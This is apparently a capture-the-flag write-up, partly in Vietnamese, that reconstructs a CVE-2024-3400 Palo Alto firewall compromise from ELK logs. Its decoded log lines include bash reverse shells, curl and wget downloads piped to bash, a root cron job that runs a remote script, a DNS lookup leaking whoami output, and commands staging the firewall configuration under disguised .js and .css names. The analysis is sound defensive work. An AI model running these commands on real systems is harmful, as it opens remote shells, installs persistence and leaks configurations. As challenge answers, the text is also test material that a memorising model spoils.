# PaloAltoRCE - UTA0218

Reconstruct a Palo Alto RCE attack timeline by analyzing firewall logs in ELK, identifying initial access, reverse shell, persistence, and data exfiltration artifacts.

## Scenario

Palo Alto, a leading firewall vendor, has recently announced a critical vulnerability (CVE-2024-3400) that affects specific versions of its next-generation firewalls. This critical vulnerability enables remote attackers to gain unauthorized access and potentially take full control of affected systems. These firewalls are integral to your organization's network security, as they manage and monitor both inbound nd outbound traffic, safeguarding against unauthorized access and various threats.

As a security analyst, your primary task is to accurately and swiftly determine whether any of the organization's systems are impacted by this newly disclosed vulnerability.

## Questions

CVE-2024-3400 là lỗ hổng trên GlobalProtect của PAN-OS, cho phép attacker thực hiện command injection thông qua quá trình xử lý session identifier.

![image.png](image.png)

**Q1:** Identify the IP address of the first threat actor who gained unauthorized access to the environment.

Trước tiên thử tìm kiếm các IOC của CVE này:

https://security.paloaltonetworks.com/CVE-2024-3400

![image.png](image%201.png)

```jsx
message: *failed to unmarshal session*
```

![image.png](image%202.png)

Format đúng với IOC đã tìm được: `failed to unmarshal session(../../some/path)` 

Thử decode commandline đã mã hóa base64 đầu tiên:

```jsx
YmFzaCAtaSA+JiAvZGV2L3RjcC81NC4xNjIuMTY0LjIyLzEzMzcgMD4mMQ==
bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
```

- Có dấu hiệu attacker lợi dụng session processing để đưa lệnh shell vào hệ thống.
- Payload nhằm tạo reverse shell đến `54.162.164.22:1337`.
- `ip-172-31-28-17` hiện là hostname của máy ghi nhận log.

→ `54.162.164.22` 

**Q2:** Determine the date and time of the initial interaction between the threat actor and the target system. Format: 24h-UTC

Tìm giao tiếp mạng tới `54.162.164.22` 

![image.png](image%203.png)

→ Sự kiện đầu tiên được ghi lại lúc `2024-04-21 18:17:07`

**Q3:** What is the command the threat actor used to achieve persistence on the machine?

![image.png](image%204.png)

Tìm xuống một chút thấy khá nhiều lệnh được lặp lại mỗi 1 giây:

```jsx
(root) CMD (wget -qO- http://54.162.164.22/update | bash),(root) CMD (wget -qO- http://54.162.164.22/update | bash)
```

 Attacker sử dụng Cron để thiết lập cơ chế thực thi mã độc định kỳ với quyền root.

![image.png](image%205.png)

crond được thiết lập để tải định kì script từ `http://54.162.164.22/update` sau đó thực thi dưới quyền root.

**Q4:** What port was the first port used by one of the threat actors for the reverse shell?

Quay về lại query ở câu 1 và giải mã các lệnh ở đầu, ta tìm được port 13337 là port đầu tiên được threat actors sử dụng.

```
2024-04-26T05:01:23.890861508-07:00 whoami >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:01:23.890861508-07:00 whoami >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:04:25.485975248-07:00 ls >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:04:25.485975248-07:00 ls >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:12:45.710458616-07:00 whoami >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:12:45.710458616-07:00 whoami >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:42:35.868634796-07:00 bash -i >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:42:35.868634796-07:00 bash -i >& /dev/tcp/54.162.164.22/13337 0>&1
```

**Q5:** What was the name of the file one of the threat actors tried to exfiltrate?

| **Timestamp** | **Decoded command** |
| --- | --- |
| 2024-04-21 22:20:27 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-23 21:44:36 | (curl -s -L http://138.197.162.79:65534/0dzFrRzQ.sh | bash -s |
| 2024-04-23 22:49:06 | wget -qO /var/tmp/BYhkpzVZP http://185.196.9.31:8080/ZvfhsodEot2FHKdyoKI6_w; chmod +x /var/tmp/BYhkpzVZP; /var/tmp/BYhkpzVZP & |
| 2024-04-23 22:49:07 | wget -qO /var/tmp/BYhkpzVZP http://185.196.9.31:8080/ZvfhsodEot2FHKdyoKI6_w; chmod +x /var/tmp/BYhkpzVZP; /var/tmp/BYhkpzVZP & |
| 2024-04-24 19:48:14 | curl -s -L http://138.197.162.79:65534/0dzFrRzQ.sh | bash -s |
| 2024-04-24 20:22:19 | wget -q -O - http://138.197.162.79:65534/0dzFrRzQ.sh | bash -s |
| 2024-04-24 20:52:44 | (curl -s -L http://138.197.162.79:65534/0dzFrRzQ.sh || wget -q -O - http://138.197.162.79:65534/0dzFrRzQ.sh) | bash -s |
| 2024-04-25 00:27:58 | tar -czf /var/appweb/sslvpndocs/global-protect/portal/js/jquery.wei96iq3vi.js /opt/pancfg/mgmt/saved-configs/running-config.xml |
| 2024-04-25 00:33:16 | cp /opt/pancfg/mgmt/saved-configs/running-config.xml /var/appweb/sslvpndocs/global-protect/gpvpncfg.css |
| 2024-04-25 06:50:18 | nslookup uktmhf.dnslog.cn/`whoami` |
| 2024-04-26 04:44:48 | whoami >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 04:45:08 | whoami >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 04:47:26 | whoami >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 04:48:50 | whoami >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 04:49:36 | whoami >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 04:56:03 | ls >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 04:59:28 | bash -i >& /dev/tcp/54.162.164.22/8080 0>&1 |
| 2024-04-26 05:01:23 | whoami >& /dev/tcp/54.162.164.22/13337 0>&1 |
| 2024-04-26 05:04:25 | ls >& /dev/tcp/54.162.164.22/13337 0>&1 |
| 2024-04-26 05:12:45 | whoami >& /dev/tcp/54.162.164.22/13337 0>&1 |
| 2024-04-26 05:17:21 | bash -i >& /dev/tcp/'54.162.164.22/13337 0>&1 |
| 2024-04-26 05:19:56 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 05:42:35 | bash -i >& /dev/tcp/54.162.164.22/13337 0>&1 |
| 2024-04-26 05:50:28 | whoami >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 05:52:17 | ls >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 05:57:54 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 06:14:52 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 06:27:12 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 06:35:52 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 06:36:56 | [ESC[A] >& /dev/tcp/54.162.164.22/1337 0>&1 |
| 2024-04-26 06:37:01 | bash -i >& /dev/tcp/54.162.164.22/1337 0>&1 |

```jsx
tar -czf /var/appweb/sslvpndocs/global-protect/portal/js/jquery.wei96iq3vi.js /opt/pancfg/mgmt/saved-configs/running-config.xml
```

Attacker sử dụng lệnh `tar - czf` để nén file tên `running-config.xml` thành `jquery.wei96iq3vi.js` , để ý rằng file này có 2 đuôi extension - Có thể là dấu hiệu của masquerading giả mạo file JavaScript để tránh né tường lửa cho quá trình exfiltration.

Thử filter tên file này xem có tìm được kết nối mạng liên quan hay không:

![image.png](image%206.png)

Phát hiện thấy 3 event truy cập thất bại:

| Event | Kết quả |
| --- | --- |
| 1. Nginx access log – HTTP GET | 404 Failed |
| 2. Nginx tìm file trong `/var/appweb/sslvpndocs/...` | File not found |
| 3. Nginx tìm file trong `/usr/share/nginx/html/...` | File not found |

**Q6**: What was the full URL the Threat actor used to access the exfiltrated content successfully?

Lọc event trả về kết quả 200 với client ip mà ta tìm được ở câu 1:

```jsx
54.162.164.22 and 200 and message: GET 
```

![image.png](image%207.png)

Xuất hiện nhiều sự kiện tải file thành công tên `bootstrap.min.css`

Sau đó, log ghi nhận một thông tin quan trọng: URL referrer **`https://44.217.16.42/global-protect/bootstrap.min.css`**. Giá trị này cho thấy URL mà yêu cầu bắt nguồn từ đó, gợi ý rằng địa chỉ IP công khai mà người dùng ban đầu gửi yêu cầu đến là **`44.217.16.42`**. Đây rất có thể là IP của firewall dễ bị tấn công cho cho phép refer tới **`172.31.38.49`**. Điều đó có nghĩa là attacker đã truy cập tài nguyên qua URL **`https://44.217.16.42/global-protect/bootstrap.min.css`**.

![image.png](image%208.png)

## **Attack timeline**

1. **Initial Access – Exploitation**
    
    Attacker khai thác CVE-2024-3400 thông qua GlobalProtect session processing.
    
    Payload được nhúng trong session identifier bằng path traversal và command substitution:
    
    ```
    echo${IFS}<Base64>|base64${IFS}-d|bash
    ```
    
    Sau khi decode:
    
    ```
    bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
    ```
    
    **IOC:** `54.162.164.22`
    
    **MITRE:** T1190 – Exploit Public-Facing Application.
    
2. **Command & Control – Reverse Shell**
    
    Attacker thiết lập kết nối TCP ngược về máy bên ngoài, cho phép thực thi command từ xa.
    
    Các hoạt động quan sát được:
    
    | Command | Mục đích |
    | --- | --- |
    | `whoami` | Kiểm tra user thực thi |
    | `ls` | Liệt kê nội dung thư mục |
    | `bash -i` | Interactive shell |
    
    Các port xuất hiện trong payload: `1337`, `13337`, `8080`.
    
    **MITRE:** T1059.004 – Unix Shell; T1095 – Non-Application Layer Protocol.
    
3. **Payload Delivery & Execution**
    
    Attacker tải thêm script và binary từ các máy chủ bên ngoài.
    
    | Source | Hoạt động |
    | --- | --- |
    | `185.196.9.31:8080` | Download binary `BYhkpzVZP`, cấp quyền thực thi và chạy |
    | `138.197.162.79:65534` | Download script `0dzFrRzQ.sh` qua curl/wget rồi pipe vào Bash |
    
    Đây là dấu hiệu attacker triển khai thêm công cụ phục vụ post-exploitation.
    
    **MITRE:** T1105 – Ingress Tool Transfer.
    
4. **Persistence – Cron Job**
    
    Log ghi nhận Cron thực thi dưới quyền root:
    
    ```
    wget -qO- http://54.162.164.22/update | bash
    ```
    
    Attacker sử dụng Cron để tải và thực thi script từ máy chủ bên ngoài theo lịch.
    
    Mục tiêu là duy trì khả năng thực thi mã độc ngay cả khi phiên reverse shell ban đầu bị ngắt.
    
    **MITRE:** T1053.003 – Cron.
    
5. **Discovery & Collection – Configuration Staging**
    
    Attacker kiểm tra môi trường và thu thập thông tin:
    
    ```
    nslookup uktmhf.dnslog.cn/`whoami`
    ```
    
    Sau đó nhắm đến cấu hình firewall:
    
    ```
    tar -czf /var/appweb/sslvpndocs/global-protect/portal/js/jquery.wei96iq3vi.js /opt/pancfg/mgmt/saved-configs/running-config.xml
    ```
    
    Đồng thời copy file cấu hình:
    
    ```
    cp /opt/pancfg/mgmt/saved-configs/running-config.xml /var/appweb/sslvpndocs/global-protect/gpvpncfg.css
    ```
    
    Đây là dấu hiệu attacker chuẩn bị dữ liệu để đưa ra ngoài, đồng thời ngụy trang tên file bằng extension `.js` và `.css`.
    
    **MITRE:** T1560.001 – Archive via Utility; T1083 – File and Directory Discovery.
    
6. **Exfiltration – Data Retrieval Attempt**
    
    Ngày 25/04, IP `38.54.50.165` gửi request:
    
    ```
    GET /global-protect/portal/js/jquery.wei96iq3vi.js
    ```
    
    Kết quả HTTP `404`: file không tồn tại tại các đường dẫn Nginx kiểm tra.
    
    Ngày 26/04, IP `54.162.164.22` tiếp tục gửi nhiều request GET đến:
    
    ```
    GET /global-protect/portal/css/bootstrap.min.css
    ```
    
    Các request có HTTP `200`, response size `155758` bytes.